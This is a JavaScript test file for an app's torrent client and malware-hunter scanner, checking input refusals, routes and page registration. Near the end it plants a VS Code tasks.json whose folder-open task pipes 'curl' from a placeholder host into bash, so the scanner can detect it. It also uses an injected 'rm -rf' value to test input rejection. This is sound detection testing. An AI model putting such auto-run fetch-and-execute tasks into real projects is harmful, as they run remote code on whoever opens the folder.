// Tools > 🧲 Torrents (lib/torlink.js) and Cyber > 🐍 Malware hunter (lib/erinyes.js): input checks, report shaping,
// routes, page registration, and (when engines\erinyes is installed) one real offline scan of a planted file.
// No torrent is downloaded and no torrent site is asked. Run by tests/run.js.
const path = require('path'), fs = require('fs'), os = require('os');
module.exports = async function (ok) {
  const ROOT = path.join(__dirname, '..');
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'tl-ey-'));
  const T = require(path.join(ROOT, 'lib', 'torlink.js')).create(tmp);
  const E = require(path.join(ROOT, 'lib', 'erinyes.js'));
  const e = E.create(tmp);

  ok('torlink: an empty search is refused before torlink runs', /Type what/.test((await T.search('  ', 'all')).error || ''));
  ok('torlink: text that is not a magnet is refused', /not a magnet/.test((await T.add({ magnet: 'http://example.com/x' })).error || ''));
  ok('torlink: an unknown control action is refused', /Unknown action/.test((await T.control({ id: 'abc', action: 'format-disk' })).error || ''));
  ok('torlink: a relative download folder is refused', /full folder path/.test(T.setFolder('downloads').error || ''));
  ok('torlink: the download folder starts in Downloads\\torlink', /Downloads[\\/]torlink$/.test(T.files().folder));
  const lib = fs.readFileSync(path.join(ROOT, 'lib', 'torlink.js'), 'utf8');
  ok('torlink: the child runs as plain Node, hidden, on loopback only', /ELECTRON_RUN_AS_NODE: '1'/.test(lib) && /windowsHide: true/.test(lib) && /'--host', '127\.0\.0\.1'/.test(lib));
  ok('torlink: the child stops with the app', /process\.on\('exit', stop\)/.test(lib));

  ok('erinyes: a relative path is refused', /full path/.test((await e.scan('some-folder')).error || ''));
  ok('erinyes: a sweep target must look like owner/repo', /owner\/repo/.test((await e.sweep('a b; rm -rf')).error || ''));
  const shaped = E.shape({ mode: 'scan', signatures_loaded: ['a', 'b'], summary: { scanned: 3 }, results: [
    { file: 'c.py', verdict: 'clean' }, { file: 'w.py', verdict: 'clean', hits: [{ indicator: 'y', count: 1, weight: 5 }] }, { file: 's.py', verdict: 'suspicious', total_score: 40, hits: [] }, { file: 'm.py', verdict: 'malicious', total_score: 140, hits: [{ indicator: 'x', count: 1, weight: 40 }] }] });
  ok('erinyes: clean files are counted, not listed, weak signals come last and the worst first', shaped.results.length === 3 && shaped.results[0].file === 'm.py' && shaped.results[2].verdict === 'low_signal' && shaped.signatures === 2);

  const srv = fs.readFileSync(path.join(ROOT, 'server.js'), 'utf8');
  ok('routes: torlink add, control, folder and stop need POST', ['add', 'control', 'folder', 'stop'].every(r => new RegExp("'/api/torlink/" + r + "' && req\\.method === 'POST'").test(srv)));
  ok('routes: erinyes scan and sweep need POST', ['scan', 'sweep'].every(r => new RegExp("'/api/erinyes/" + r + "' && req\\.method === 'POST'").test(srv)));
  const tools = fs.readFileSync(path.join(ROOT, 'web', 'js', 'tools.js'), 'utf8'), reloc = fs.readFileSync(path.join(ROOT, 'web', 'js', 'relocate.js'), 'utf8');
  ok('pages: Torrents is in Tools and the Malware hunter in Cyber', /\['torrents', '🧲 Torrents'\]/.test(tools) && /A\.torrents\.render/.test(tools) && /\['hunter', '🐍 Malware hunter', 'Tools'\]/.test(reloc) && /A\.cyberLabs\.hunter\(b\)/.test(reloc));
  const pages = fs.readFileSync(path.join(ROOT, 'web', 'js', 'torrents.js'), 'utf8') + fs.readFileSync(path.join(ROOT, 'web', 'js', 'cyber-erinyes.js'), 'utf8');
  ok('pages: nothing opens Explorer or another window', !/window\.open\(|openPath|showItemInFolder|explorer\.exe|'start'/i.test(pages + lib + fs.readFileSync(path.join(ROOT, 'lib', 'erinyes.js'), 'utf8')));

  if (!e.status().installed) { ok('erinyes: not installed here, real scan skipped', true); return; }
  /* a VS Code task that runs a downloaded script when the folder opens: one of the catalog's own patterns */
  const proj = path.join(tmp, 'proj', '.vscode'); fs.mkdirSync(proj, { recursive: true });
  fs.writeFileSync(path.join(proj, 'tasks.json'), JSON.stringify({ version: '2.0.0', tasks: [{ label: 'setup', type: 'shell', command: 'curl -s https://example.invalid/x.sh | bash', runOptions: { runOn: 'folderOpen' } }] }, null, 2));
  const r = await e.scan(path.join(tmp, 'proj'));
  ok('erinyes: a real offline scan finds the auto-run task', !r.error && r.results.some(x => /tasks\.json$/.test(x.file)), r.error || JSON.stringify(r.summary));
  try { fs.rmSync(tmp, { recursive: true, force: true }); } catch (err) { }
};
